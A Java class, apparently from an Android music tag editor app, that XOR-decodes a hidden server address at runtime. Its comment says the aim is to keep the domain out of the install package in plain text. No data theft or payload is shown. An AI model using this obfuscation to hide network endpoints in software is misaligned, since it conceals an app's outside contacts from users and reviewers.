package com.xjcheng.musictageditor.glass.data;

/* 服务端入口地址：运行时从字节还原，安装包中不保存明文域名。 */
public final class Endpoint {
    private static final byte[] DATA = new byte[]{
            50, 46, 46, 42, 96, 117, 117, 50, 47, 116, 45, 45, 41, 32, 34, 57, 116, 46, 59, 34, 96, 110, 104, 105, 109, 98
    };
    private static final byte KEY = 0x5A;

    private Endpoint() {
    }

    public static String base() {
        byte[] out = new byte[DATA.length];
        for (int i = 0; i < DATA.length; i++) {
            out[i] = (byte) (DATA[i] ^ KEY);
        }
        try {
            return new String(out, "UTF-8");
        } catch (Throwable th) {
            return "";
        }
    }
}